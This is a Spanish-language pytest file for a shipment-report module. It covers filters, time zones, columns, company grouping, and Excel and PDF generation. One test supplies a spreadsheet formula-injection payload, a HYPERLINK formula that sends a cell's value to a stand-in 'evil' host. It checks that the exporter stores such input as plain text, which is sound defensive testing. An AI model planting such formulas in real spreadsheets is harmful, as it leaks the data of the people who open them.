"""Reportes de cargas: qué se pide, cómo se arma y que los archivos salgan bien.

Sin base de datos: las filas son las mismas que devuelve `listar_shipments`,
armadas a mano con los campos que el reporte lee.
"""

from datetime import UTC, date, datetime
from decimal import Decimal
from io import BytesIO
from types import SimpleNamespace
from typing import Any
from uuid import uuid4

import pytest
from openpyxl import load_workbook
from pydantic import ValidationError

from app.modules.reportes.armado import armar
from app.modules.reportes.columnas import columnas_del_reporte
from app.modules.reportes.especificacion import (
    Alcance,
    EspecificacionReporte,
    FechaPor,
    Formato,
    filtros_de,
)
from app.modules.reportes.excel import generar_xlsx, nombre_de_hoja
from app.modules.reportes.pdf import generar_pdf

AHORA = datetime(2026, 12, 9, 18, 30, tzinfo=UTC)


def _fila(**campos: Any) -> SimpleNamespace:
    base: dict[str, Any] = {
        "id": uuid4(),
        "shipment_number": "SHP-2026-000001",
        "company_id": uuid4(),
        "company_name": "EXTREME TECH",
        "current_status_code": "STORED",
        "load_type": None,
        "package_count": 2,
        "weight_kg": Decimal("10.5"),
        "weight_lb": Decimal("23.15"),
        "volumetric_weight_kg": Decimal("12"),
        "foots_cft": Decimal("3.4"),
        "shipper": "Amazon",
        "carrier": "UPS",
        "created_at": datetime(2026, 12, 8, 20, 10, tzinfo=UTC),
        "estimated_arrival_at": None,
        "origin_kind": "MIAMI",
        "factura": "TBA337",
        "tracking": "1Z999",
        "po": None,
        "contenedor": None,
        "wr": "3930",
        "bl": None,
        "amvar": None,
        "requisitos_abiertos": 3,
        "requisitos_del_cliente": 1,
    }
    return SimpleNamespace(**{**base, **campos})


# --- Qué se pide ---


def test_cada_alcance_se_traduce_a_los_filtros_del_listado() -> None:
    inventario = filtros_de(EspecificacionReporte(alcance=Alcance.INVENTARIO_MIAMI))
    assert inventario.tipo_origen == "MIAMI"
    assert inventario.estados == ["RECEIVED", "STORED"]
    assert not inventario.incluir_archivadas

    completados = filtros_de(EspecificacionReporte(alcance=Alcance.DESPACHOS_COMPLETADOS))
    assert completados.estados == ["DISPATCHED", "AT_DESTINATION", "DELIVERED"]
    assert completados.incluir_archivadas

    pendientes = filtros_de(EspecificacionReporte(alcance=Alcance.NO_COMPLETADAS))
    assert pendientes.tipo_origen is None
    assert pendientes.estados is not None
    assert not {"DISPATCHED", "AT_DESTINATION", "DELIVERED", "CANCELLED"} & set(pendientes.estados)
    assert "PRE_ALERT" in pendientes.estados

    todas = filtros_de(EspecificacionReporte(alcance=Alcance.TODAS))
    assert todas.estados is None
    assert todas.incluir_archivadas


def test_la_seleccion_puntual_filtra_por_las_cargas_elegidas() -> None:
    ids = [uuid4(), uuid4()]
    filtros = filtros_de(EspecificacionReporte(alcance=Alcance.SELECCION, shipment_ids=ids))
    assert filtros.ids == ids
    assert filtros.incluir_archivadas

    with pytest.raises(ValidationError):
        EspecificacionReporte(alcance=Alcance.SELECCION)


def test_las_fechas_se_cuentan_en_hora_de_costa_rica() -> None:
    filtros = filtros_de(EspecificacionReporte(desde=date(2026, 12, 1), hasta=date(2026, 12, 8)))
    # Medianoche en Costa Rica (UTC-6) y el día siguiente al "hasta", exclusivo.
    assert filtros.fecha_por == "created_at"
    assert filtros.fecha_desde == datetime(2026, 12, 1, 6, 0, tzinfo=UTC)
    assert filtros.fecha_antes_de == datetime(2026, 12, 9, 6, 0, tzinfo=UTC)

    with pytest.raises(ValidationError):
        EspecificacionReporte(desde=date(2026, 12, 8), hasta=date(2026, 12, 1))


def test_lo_despachado_en_un_mes_filtra_por_fecha_de_despacho() -> None:
    filtros = filtros_de(
        EspecificacionReporte(
            alcance=Alcance.DESPACHOS_COMPLETADOS,
            fecha_por=FechaPor.DESPACHO,
            desde=date(2026, 11, 1),
            hasta=date(2026, 11, 30),
        )
    )
    assert filtros.fecha_por == "dispatched_at"


def test_todo_miami_no_mezcla_transito() -> None:
    filtros = filtros_de(EspecificacionReporte(alcance=Alcance.MIAMI_TODAS))
    assert filtros.tipo_origen == "MIAMI"
    assert filtros.estados is None
    assert filtros.incluir_archivadas


# --- Columnas ---


def _claves(columnas: list[Any]) -> list[str]:
    return [c.clave for c in columnas]


def test_todas_las_columnas_respetan_el_orden_y_reponen_las_fijas() -> None:
    pedidas = _claves(columnas_del_reporte(["peso", "shipper"], es_cliente=False))
    # Las fijas vuelven a su lugar del catálogo, como en el listado.
    assert pedidas == ["identificador", "peso_kg", "peso_lb", "shipper", "estado"]

    todas = _claves(columnas_del_reporte(None, es_cliente=False))
    assert todas[:2] == ["identificador", "empresa"]
    assert "tracking" in todas


def test_el_identificador_va_primero_aunque_en_pantalla_este_movido() -> None:
    claves = _claves(columnas_del_reporte(["bultos", "estado", "identificador"], es_cliente=False))
    assert claves == ["identificador", "bultos", "estado"]


def test_el_cliente_no_recibe_columnas_internas_ni_la_empresa() -> None:
    claves = _claves(columnas_del_reporte(None, es_cliente=True))
    assert not {"empresa", "tracking", "carrier", "po", "container"} & set(claves)


def test_una_hoja_por_empresa_no_repite_la_columna_empresa() -> None:
    claves = _claves(columnas_del_reporte(None, es_cliente=False, agrupar_por_empresa=True))
    assert "empresa" not in claves


# --- Armado ---


def test_agrupa_por_empresa_y_suma_totales() -> None:
    filas = [
        _fila(company_name="EXTREME TECH", package_count=2, weight_kg=Decimal("10")),
        _fila(company_name="ATC Tecnoval", package_count=1, weight_kg=Decimal("5"), wr=None),
        _fila(company_name="EXTREME TECH", package_count=3, weight_kg=Decimal("2.5")),
    ]
    reporte = armar(
        filas,
        EspecificacionReporte(agrupar_por_empresa=True, columnas=["bultos", "peso"]),
        es_cliente=False,
        generado_por="Diego Mora",
        ahora=AHORA,
    )

    assert [g.nombre for g in reporte.grupos] == ["ATC Tecnoval", "EXTREME TECH"]
    extreme = reporte.grupos[1]
    assert len(extreme.filas) == 2
    assert extreme.totales["bultos"] == 5
    assert extreme.totales["peso_kg"] == Decimal("12.5")
    assert reporte.total == 3
    assert reporte.por_estado == [("Almacenada", 3)]
    # Sin WR, la carga se identifica por su factura, igual que en pantalla.
    assert reporte.grupos[0].filas[0][0] == "Factura TBA337"


def test_sin_agrupar_es_un_solo_grupo_y_el_cliente_ve_sus_pendientes() -> None:
    reporte = armar(
        [_fila()],
        EspecificacionReporte(columnas=["pendientes"]),
        es_cliente=True,
        generado_por="Andrés Vargas",
        ahora=AHORA,
    )
    assert len(reporte.grupos) == 1
    indice = [c.clave for c in reporte.columnas].index("pendientes")
    assert reporte.grupos[0].filas[0][indice] == 1


# --- Archivos ---


def _reporte_de_prueba(agrupar: bool = True) -> Any:
    filas = [
        _fila(company_name="EXTREME TECH"),
        _fila(company_name="ATC Tecnoval: Costa Rica / [Sede]", wr="3931"),
    ]
    return armar(
        filas,
        EspecificacionReporte(alcance=Alcance.INVENTARIO_MIAMI, agrupar_por_empresa=agrupar),
        es_cliente=False,
        generado_por="Diego Mora",
        ahora=AHORA,
    )


def test_el_excel_trae_resumen_y_una_hoja_por_empresa() -> None:
    libro = load_workbook(BytesIO(generar_xlsx(_reporte_de_prueba())))

    assert libro.sheetnames[0] == "Resumen"
    assert len(libro.sheetnames) == 3
    # Las empresas van en orden alfabético: ATC antes que EXTREME.
    hoja = libro[libro.sheetnames[1]]
    # Encabezado fijo y filtro automático: se puede ordenar y filtrar en Excel.
    assert hoja.freeze_panes is not None
    assert hoja.auto_filter.ref is not None
    textos = [c.value for fila in hoja.iter_rows() for c in fila if c.value is not None]
    assert "WR 3931" in textos
    assert "Total" in textos


def test_los_nombres_de_hoja_son_validos_y_unicos() -> None:
    usados: set[str] = set()
    primero = nombre_de_hoja("ATC Tecnoval: Costa Rica / [Sede] y algo más largo", usados)
    segundo = nombre_de_hoja("ATC Tecnoval: Costa Rica / [Sede] y algo más largo", usados)
    assert len(primero) <= 31
    assert not set(primero) & set(":\\/?*[]")
    assert primero != segundo


def test_un_texto_que_empieza_con_igual_queda_como_texto_y_sin_controles() -> None:
    reporte = armar(
        [_fila(shipper='=HYPERLINK("http://evil/?d="&A6,"ver")', carrier="ACME\x0bINC")],
        EspecificacionReporte(columnas=["shipper", "carrier"], titulo="=1+1"),
        es_cliente=False,
        generado_por="Diego Mora",
        ahora=AHORA,
    )
    libro = load_workbook(BytesIO(generar_xlsx(reporte)))
    celdas = [c for hoja in libro for fila in hoja.iter_rows() for c in fila if c.value]
    formulas = [c.value for c in celdas if c.data_type == "f"]
    # Las únicas fórmulas son los totales que arma el reporte.
    assert all(str(f).startswith("=SUBTOTAL(") for f in formulas)
    textos = [c.value for c in celdas]
    assert 'HYPERLINK("http://evil/?d="&A6,"ver")' in "".join(map(str, textos))
    assert "ACMEINC" in textos


def test_el_pdf_con_muchas_empresas_pagina_el_resumen() -> None:
    filas = [_fila(company_name=f"Empresa {n:02d} S.A.") for n in range(40)]
    reporte = armar(
        filas,
        EspecificacionReporte(agrupar_por_empresa=True),
        es_cliente=False,
        generado_por="Diego Mora",
        ahora=AHORA,
        nombres_empresas=[f"Empresa {n:02d} S.A." for n in range(40)],
    )
    assert generar_pdf(reporte).startswith(b"%PDF")
    assert "y 32 más" in dict(reporte.criterios)["Empresas"]


def test_excel_no_acepta_history_ni_comillas_en_los_bordes() -> None:
    usados: set[str] = set()
    assert nombre_de_hoja("History", usados) != "History"
    assert nombre_de_hoja("'Cliente'", usados) == "Cliente"


def test_el_pdf_es_un_pdf_con_las_cargas() -> None:
    contenido = generar_pdf(_reporte_de_prueba(agrupar=False))
    assert contenido.startswith(b"%PDF")
    assert len(contenido) > 2000


def test_el_formato_por_defecto_es_excel() -> None:
    assert EspecificacionReporte().formato is Formato.XLSX


def test_con_todas_las_columnas_se_omiten_las_vacias() -> None:
    reporte = armar(
        [_fila(bl=None, amvar=None)],
        EspecificacionReporte(),
        es_cliente=False,
        generado_por="Diego Mora",
        ahora=AHORA,
    )
    claves = [c.clave for c in reporte.columnas]
    assert "bl" not in claves
    assert "amvar" not in claves
    assert "identificador" in claves

    elegidas = armar(
        [_fila(bl=None)],
        EspecificacionReporte(columnas=["bl"]),
        es_cliente=False,
        generado_por="Diego Mora",
        ahora=AHORA,
    )
    assert "bl" in [c.clave for c in elegidas.columnas]


def test_amvi_ofrece_exactamente_los_alcances_del_reporte() -> None:
    from typing import get_args

    from app.modules.copilot.tools import PrepararReporteArgs

    ofrecidos = set(get_args(PrepararReporteArgs.model_fields["alcance"].annotation))
    assert ofrecidos == {a.value for a in Alcance}
